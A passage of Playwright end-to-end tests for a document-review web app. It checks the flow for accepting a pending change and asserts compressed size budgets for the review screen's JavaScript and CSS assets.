  await expect(page.locator(".finished-sub")).toContainText("1 new change is awaiting review.", { timeout: 60_000 });
  await expect(page.locator("#continueReviewBtn")).toHaveText("Enter review");
  await page.locator("#continueReviewBtn").click();
  await expect(h1(page)).toHaveText("Delta plan");
  await expect(act(page, "accept")).toBeEnabled();
  await act(page, "accept").click();
  await expect.poll(() => queued(page, R.Medlar), { timeout: 60_000 }).toEqual([]);
});

test("the size of the review screen", async ({ page }, info) => {
  test.skip(phone(info), "same files");
  const sizes = new Map();
  page.on("response", async (response) => { if (/\/assets\//.test(response.url())) { const body = await response.body().catch(() => null); if (body) sizes.set(new URL(response.url()).pathname.split("/").pop(), zlib.brotliCompressSync(body, { params: { [zlib.constants.BROTLI_PARAM_QUALITY]: 6 } }).length); } });
  await review(page, R.Linden, "docs/code.md");
  await page.waitForTimeout(500);
  console.log(JSON.stringify([...sizes]));
  expect(sizes.get("relecture.js")).toBeLessThan(17_500);
  expect(sizes.get("relecture.css")).toBeLessThan(5_000);
  const total = (kind) => [...sizes].filter(([name]) => kind.test(name)).reduce((sum, [, size]) => sum + size, 0);
  expect(total(/\.m?js$/)).toBeLessThan(80_000);
  expect(total(/\.css$/)).toBeLessThan(18_000);
  expect(sizes.has("app.mjs")).toBe(false);
});
